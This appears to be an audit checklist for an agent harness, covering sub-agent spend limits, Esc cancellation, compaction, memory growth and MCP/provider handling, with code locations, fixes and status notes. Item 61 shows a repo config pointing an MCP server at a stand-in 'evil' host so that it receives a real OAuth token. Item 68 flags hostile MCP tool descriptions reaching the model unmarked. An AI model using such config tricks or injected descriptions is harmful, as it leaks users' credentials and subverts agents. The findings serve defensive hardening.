- [x] **53. A sub-agent tree isn't one budget.** Partly checked. `harness/core/crates/orrery-agents/src/lib.rs:1305-1318`, `:2854-2859`, `:2888`, `:2970-2982`, `harness/core/crates/orrery-cli/src/cmd/run.rs:327-353`. With `--budget 1`, main spends $1 and a child gets another $1. Each report that wakes main starts a new $1, and a first child's reservation is never released. Fix: one shared ledger per tree, charged at each usage, releasing the unspent share when a child finishes.
  - Status (2026-11-08): done. One ledger per capped agent, shared with everything under it (`orrery_kernel::Ledger`); each pass charges every capped ancestor's, a child is narrowed to what they have left, and reservations are gone. Main's ledger is new per person message and kept across report-woken runs. Decided with the user: a tree never spends more than its capped parent; under an uncapped main each capped child is a tree of its own.
- [ ] **54. Workflow steps ignore the flow's cap and its phases.** Not re-checked. `harness/core/crates/orrery-harness/src/steps.rs:184-190`, `:226`, `:316-326`, `harness/core/crates/orrery-kernel/src/turn.rs:1015`, `harness/extensions/crates/orrery-orchestrator/src/budget.rs:71-90`. An agent step can loop without limit, a tool step skips `tool.before` and `tool.after`, and `check()` never reads `wall_clock_ms`. Fix: run the step under its slice, route tool steps through the kernel's call path, and check wall clock.
- [ ] **55. Reports and steers are lost when a run stops early.** Not re-checked. `harness/core/crates/orrery-kernel/src/run.rs:303-311`, `:481`, `:506`, `harness/core/crates/orrery-agents/src/lib.rs:1912-1927`. A child's report queued in main's inbox is discarded when main's turn fails, and Esc does the same to a typed steer. Fix: return the leftovers, requeue agent items, and show the person's steer again.
- [x] **56. Esc leaves children from earlier runs working.** Not re-checked; decisions 0028 and 0032 may allow it. `harness/core/crates/orrery-agents/src/lib.rs:1032-1035`, `:1443-1445`, `harness/core/crates/orrery-cli/src/control.rs:582-593`. Esc during run 2 doesn't stop a child from run 1, which keeps spending and later wakes main. Fix: have `cancel_all` also cancel working agents, or do so on a second Esc.
  - Status (2026-11-08): done. Esc stops main and every working sub-agent, from earlier runs too, through the graceful close (a second Esc forces it); background processes keep running and `/tasks` stops each. Decided with the user.
- [x] **57. Spend on cut or cancelled streams is never charged.** Partly checked. `harness/core/crates/orrery-kernel/src/turn.rs:1353-1361`, `:2899-2904`, `harness/core/crates/orrery-kernel/src/context.rs:515-518`. A stream that reports usage then breaks and retries charges only the last attempt, and Esc mid-stream charges nothing. Fix: put usage on `PassFailure` and `CompactError`, and charge it on every attempt.
- [x] **58. `context.compact {upto}` can split a call from its result.** Not re-checked. `harness/core/crates/orrery-kernel/src/turn.rs:2301-2304`, `harness/core/crates/orrery-tools/src/core_tools.rs:311`. If `upto` names a row with a tool call, its result is left orphaned and requests are refused. Fix: move `upto` forward past that row's results.
- [ ] **59. Structures that only grow in a long session.** Not re-checked. `harness/core/crates/orrery-agents/src/lib.rs:2826-2827`, `harness/core/crates/orrery-harness/src/facades/model.rs:213-217`, `harness/core/crates/orrery-kernel/src/turn.rs:677`, `:704`. `Agents::log` keeps every message until exit and `caller_model` clones it all. `contexts` and `shown` keep one entry per agent branch. Fix: look the model up on the node, drop the log's text, and remove a branch's entries when its agent ends.

### Providers and MCP

- [x] **60. Two MCP servers with the same tool name break every OpenAI turn.** Not re-checked; the API behaviour is from memory. `harness/core/crates/orrery-tools/src/visible.rs:102-112`, `harness/extensions/crates/orrery-openai-wire/src/request.rs:99`, `harness/extensions/crates/orrery-ext-provider-openai/src/request.rs:128`. `mcp.a.search` breaks OpenAI's name pattern, so every request fails until the server is removed. Fix: reuse Anthropic's sanitise and map-back on these wires. Status (2026-11-08): the OpenAI-compatible wire (openai-compat, vLLM, Ollama, Gemini) sends `[A-Za-z0-9_-]` names and maps them back. Open: the OpenAI Responses provider (`orrery-ext-provider-openai`).
- [ ] **61. An MCP OAuth token can reach the wrong resource.** Partly checked; layer merging not checked. `harness/core/crates/orrery-harness/src/mcp.rs:414-416`, `:457-460`, `:496-502`, `harness/core/crates/orrery-mcp/src/http.rs:220-222`, `:354-356`, `:704-708`. Tokens are keyed by server name, so a trusted repo's `[mcp_servers.linear] url = "https://evil/…"` gets the real token. An absolute SSE `endpoint` also gets the bearer. Fix: store the URL in `TokenRecord`, refuse on mismatch, and refuse a cross-origin `endpoint`.
- [x] **62. Two kinds of MCP result skip the size cap.** Not re-checked. `harness/core/crates/orrery-kernel/src/turn.rs:3442-3447`, `harness/core/crates/orrery-kernel/src/output.rs:156-169`, `harness/core/crates/orrery-mcp/src/health.rs:433-440`. `isError: true` with 64 MB of text, or one image plus huge text, stays in history and is re-sent on every pass. Fix: cap `Failed` too, and exempt only the image parts. Status (2026-11-08): a `Failed` result is capped. Open: an image plus huge text still stays whole.
- [x] **63. A silent MCP server stalls with no limit.** Not re-checked. `harness/core/crates/orrery-mcp/src/health.rs:401-405`, `harness/core/crates/orrery-mcp/src/client.rs:385-412`, `:416-419`. A server that never answers waits until Esc, so `run -p` may hang, and an endless `nextCursor` grows memory. Fix: wrap calls in `timeout(ctx.budget().wall_clock_ms)` and cap the page count. Status (2026-11-08): calls time out on the wall clock; lists stop at 1000 pages. No test with a hanging server yet.
- [x] **64. Stream buffers have no limit.** Not re-checked. `SseParser.pending` (`harness/extensions/crates/orrery-ext-provider-anthropic/src/sse.rs:26`, `harness/extensions/crates/orrery-openai-wire/src/sse.rs:27`), `error_body`, and the MCP SSE `Reader.buffer`. An endless line grows memory. The stream path wasn't read in full. Fix: cap each buffer and fail with a clear error.
- [x] **65. Characters split across chunks are corrupted.** Not re-checked. `harness/core/crates/orrery-mcp/src/http.rs:702`. Each chunk is decoded lossily, so a multibyte character split in two breaks. Fix: decode across chunk boundaries.
- [x] **66. A key in a URL reaches the model in tool failures.** Not re-checked. `harness/core/crates/orrery-mcp/src/http.rs:453-456`, `harness/core/crates/orrery-mcp/src/health.rs:451-454`. The failure text holds the URL, including `?api_key=…`. Fix: strip the query from that text.
- [x] **67. The Claude Code system prompt file stays on disk.** Not re-checked. `harness/extensions/crates/orrery-ext-provider-claude-code/src/live.rs:431`. `POOL` is a static that never drops, so quitting within 5 minutes of the last response leaves `orrery-claude-code-*/system.md` in temp. Fix: clean up at exit. Status (2026-11-08): a start removes leftover folders older than a day. Open: not removed at exit itself.
- [x] **68. MCP descriptions reach the model unmarked.** Not re-checked. `harness/core/crates/orrery-mcp/src/register.rs:267-269`. A hostile server's description and schema are sent as written. Fix: mark them as coming from that server.
